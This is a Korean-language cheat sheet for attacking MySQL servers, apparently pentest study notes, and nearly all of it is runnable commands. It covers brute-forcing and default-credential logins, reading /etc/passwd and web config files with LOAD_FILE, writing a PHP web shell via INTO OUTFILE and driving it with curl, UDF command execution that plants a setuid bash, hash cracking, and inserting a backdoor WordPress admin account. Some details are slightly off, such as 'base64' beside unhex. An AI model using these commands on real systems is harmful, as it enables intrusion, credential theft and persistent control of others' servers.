# MySQL

# MySQL (3306)

관계형 데이터베이스. 기본 자격증명, 파일 읽기/쓰기, UDF를 통한 명령 실행이 주요 공격 벡터.

---

## 1. 열거

```bash
# nmap 스크립트
nmap -p 3306 --script=mysql-info,mysql-databases,mysql-users,mysql-empty-password <IP>
nmap -p 3306 --script=mysql-brute <IP>
nmap -sV -p 3306 <IP>
```

---

## 2. 접속

```bash
# 로컬 접속
mysql -u root -p
mysql -u root                      # 패스워드 없이
mysql -u root -p'password'         # 패스워드 인라인

# 원격 접속
mysql -h <IP> -u root -p
mysql -h <IP> -u root -p'password'
mysql -h <IP> -P 3306 -u root -p

# 기본 자격증명 시도
# root / (빈칸)
# root / root
# root / mysql
# root / password
# admin / admin

# 기본 자격증명 후보 검색 (내 로컬 환경에서 실행)
sudo apt update
sudo apt install -y pipx
pipx install defaultcreds-cheat-sheet
~/.local/bin/creds search mysql

# 검색 결과는 후보이므로 실제 로그인으로 확인
# MySQL이 외부에 열려 있지 않다면, 접속 가능한 서버에 SSH로 들어간 뒤 실행
ssh <유저명>@<IP>
ss -lnt | grep ':3306'
mysql -u <DB_유저명> -p

# 연결 테스트
mysql -h <IP> -u root --connect-timeout=5 -e "SELECT 1;" 2>/dev/null

### 트러블 슈팅

# ERROR 2026 (HY000): TLS/SSL error: self-signed certificate in certificate chain
# TLS 에러로 TLS 검증을 끄기만 하면 해결된다
# 옵션으로 --ssl-mode=DISABLED 을 붙이고 만약 안될 경우 --skip-ssl=DISABLED를 붙이면 된다

```

---
## 3. 기본 명령어

```sql
-- <...> 부분은 조회하려는 DB, 테이블, 계정의 실제 이름으로 바꿔 실행

-- 데이터베이스 목록
SHOW DATABASES;

-- 현재 선택한 데이터베이스 확인 및 다른 데이터베이스 선택
SELECT DATABASE();
USE <DB명>;

-- 현재 데이터베이스의 테이블 목록
SHOW TABLES;
-- 데이터베이스를 바꾸지 않고 특정 데이터베이스의 테이블 목록 확인
SHOW TABLES FROM <DB명>;

-- 테이블의 컬럼 이름, 자료형, NULL 허용 여부 등 확인
DESCRIBE <테이블명>;
SHOW COLUMNS FROM <테이블명>;

-- 데이터 조회
-- 현재 데이터베이스의 지정한 테이블에서 모든 컬럼 조회
SELECT * FROM <테이블명>;
-- 결과가 많을 때 조회할 행 수 제한
SELECT * FROM <테이블명> LIMIT <행_수>;
-- 필요한 컬럼만 조회
SELECT <컬럼명> FROM <테이블명>;
SELECT user, password FROM mysql.user;    -- 구버전의 MySQL 사용자 해시 컬럼
SELECT user, authentication_string FROM mysql.user;    -- MySQL 5.7+ 사용자 인증 정보 컬럼

-- USER(): 접속할 때 사용한 계정, CURRENT_USER(): 권한 검사에 사용되는 계정
SELECT user();
SELECT current_user();

-- MySQL/MariaDB 버전 확인
SELECT version();

-- 데이터 저장 디렉터리와 파일 읽기/쓰기 제한 경로 확인
SHOW VARIABLES LIKE 'datadir';
SHOW VARIABLES LIKE 'secure_file_priv';    -- 파일 읽기/쓰기 허용 경로

-- 현재 계정에 부여된 권한 확인
SHOW GRANTS;
-- 특정 계정의 권한 확인: 계정명과 호스트명을 각각 바꿔 입력
SHOW GRANTS FOR '<계정명>'@'<호스트명>';
```

---

## 4. 파일 읽기 (FILE 권한 필요)

```sql
-- MySQL 서버 컴퓨터에 있는 파일을 읽음: <절대_파일_경로>를 실제 경로로 교체
SELECT LOAD_FILE('<절대_파일_경로>');

-- /etc/passwd 읽기
SELECT LOAD_FILE('/etc/passwd');

-- 웹 설정 파일 읽기
SELECT LOAD_FILE('/var/www/html/wp-config.php');
SELECT LOAD_FILE('/var/www/html/.env');

-- Windows 서버의 일반적인 시스템 파일 읽기 예시
SELECT LOAD_FILE('C:/Windows/win.ini');

-- NULL이 반환되면 파일 부재, FILE 권한 부족, 서버 프로세스의 읽기 권한 부족 등을 확인
-- secure_file_priv 확인
SHOW VARIABLES LIKE 'secure_file_priv';
```
---
## 5. 파일 쓰기 (INTO OUTFILE)

### 웹 셸 파일 작성

```sql
-- MySQL 서버와 웹 서버가 공유하는 웹 문서 루트에 작성
-- <웹_문서_루트>를 확인한 실제 경로로 교체
-- Linux 경로 예시: /var/www/html/shell.php
-- Windows 경로 예시: C:/inetpub/wwwroot/shell.php (PHP 실행이 설정된 경우)
-- FILE 권한, 서버 프로세스의 쓰기 권한, secure_file_priv 제한을 확인
SELECT "<?php system($_GET['cmd']); ?>" INTO OUTFILE '<웹_문서_루트>/shell.php';

-- 기존 Linux 웹 루트 예시
SELECT "<?php system($_GET['cmd']); ?>" INTO OUTFILE '/var/www/html/shell.php';

-- 웹 문서 루트가 아래 경로로 확인된 경우의 다른 예시
SELECT "<?php system($_GET['cmd']); ?>" INTO OUTFILE '/var/www/shell.php';
SELECT "<?php system($_GET['cmd']); ?>" INTO OUTFILE '/srv/http/shell.php';

-- INTO OUTFILE은 이미 존재하는 파일을 덮어쓰지 않음
-- secure_file_priv 확인
SHOW VARIABLES LIKE 'secure_file_priv';
-- 비어있으면 = 경로 제한 없음
-- NULL = 파일 쓰기 불가
-- 경로 = 해당 경로에서만 가능
```

### 웹 셸로 명령 실행

```bash
# 칼리에서 실행. <대상_IP>를 웹 서버 주소로 교체
# 웹 서버의 포트나 shell.php의 URL 경로가 다르면 URL도 수정

# 웹 셸이 실행되는 계정 확인
curl 'http://<대상_IP>/shell.php?cmd=whoami'

# 실행할 명령어를 URL 인코딩해서 전달
# 공백이나 역슬래시가 포함된 명령어에는 이 형식을 사용
curl -G --data-urlencode 'cmd=<실행할_명령어>' 'http://<대상_IP>/shell.php'

# Linux: 계정과 현재 디렉터리 확인
curl -G --data-urlencode 'cmd=id' 'http://<대상_IP>/shell.php'
curl -G --data-urlencode 'cmd=pwd' 'http://<대상_IP>/shell.php'

# Linux: 디렉터리 목록과 파일 내용 확인
curl -G --data-urlencode 'cmd=ls -la <디렉터리_경로>' 'http://<대상_IP>/shell.php'
curl -G --data-urlencode 'cmd=cat <파일_절대경로>' 'http://<대상_IP>/shell.php'

# Windows: 계정과 사용자 디렉터리 목록 확인
curl -G --data-urlencode 'cmd=whoami' 'http://<대상_IP>/shell.php'
curl -G --data-urlencode 'cmd=dir C:\Users' 'http://<대상_IP>/shell.php'

# Windows: 지정한 파일 내용 확인
curl -G --data-urlencode 'cmd=type C:\<디렉터리_경로>\<파일명>' 'http://<대상_IP>/shell.php'
```
---

## 6. UDF (User Defined Function) — 명령 실행

MySQL의 사용자 정의 함수로 시스템 명령 실행. root 권한 + FILE 권한 필요.

```bash
# raptor_udf2.c 또는 lib_mysqludf_sys.so 사용
# GitHub: raptor/raptor_udf

# 1단계: UDF 라이브러리 업로드
# 플러그인 디렉터리 확인
SHOW VARIABLES LIKE 'plugin_dir';
# → /usr/lib/mysql/plugin/

# 2단계: 바이너리를 base64로 인코딩해서 MySQL에 쓰기
SELECT unhex('HEX_OF_SO_FILE') INTO DUMPFILE '/usr/lib/mysql/plugin/udf.so';

# 3단계: UDF 생성
CREATE FUNCTION sys_exec RETURNS int SONAME 'udf.so';

# 4단계: 명령 실행
SELECT sys_exec('id > /tmp/output');
SELECT sys_exec('cp /bin/bash /tmp/bash; chmod +s /tmp/bash');

# 정리
DROP FUNCTION sys_exec;
```

---

## 7. 해시 크래킹

```sql
-- MySQL 사용자 해시 추출
SELECT user, password FROM mysql.user;
SELECT user, authentication_string FROM mysql.user;
```

```bash
# MySQL 해시 크랙
# 형식: *HASH (SHA1 기반)
hashcat -m 300 mysql_hash.txt /usr/share/wordlists/rockyou.txt
john --format=mysql-sha1 mysql_hash.txt --wordlist=rockyou.txt
```

---

## 8. 브루트포스

```bash
# hydra
hydra -l root -P /usr/share/wordlists/rockyou.txt <IP> mysql

# medusa
medusa -h <IP> -u root -P rockyou.txt -M mysql

# nmap
nmap -p 3306 --script=mysql-brute --script-args userdb=users.txt,passdb=pass.txt <IP>
```

---

## 9. WordPress DB에서 자격증명 탈취

```sql
USE wordpress;
SELECT user_login, user_pass FROM wp_users;

-- 새 관리자 추가
INSERT INTO wp_users (user_login, user_pass, user_nicename, user_email, user_status)
VALUES ('hacker', MD5('hacked123'), 'hacker', 'hacker@hack.com', '0');

INSERT INTO wp_usermeta (umeta_id, user_id, meta_key, meta_value)
VALUES (NULL,
  (SELECT ID FROM wp_users WHERE user_login = 'hacker'),
  'wp_capabilities',
  'a:1:{s:13:"administrator";s:1:"1";}');
```

---

## 팁

- `secure_file_priv = ""` 이면 파일 읽기/쓰기 모두 가능
- 원격 접속이 허용된 계정 확인: `SELECT host, user FROM mysql.user`
- 웹 앱 DB 접속 계정은 보통 제한적 → root 계정이 다를 수 있음
- `mysqldump`로 전체 DB 덤프 가능 (자격증명 획득 시)
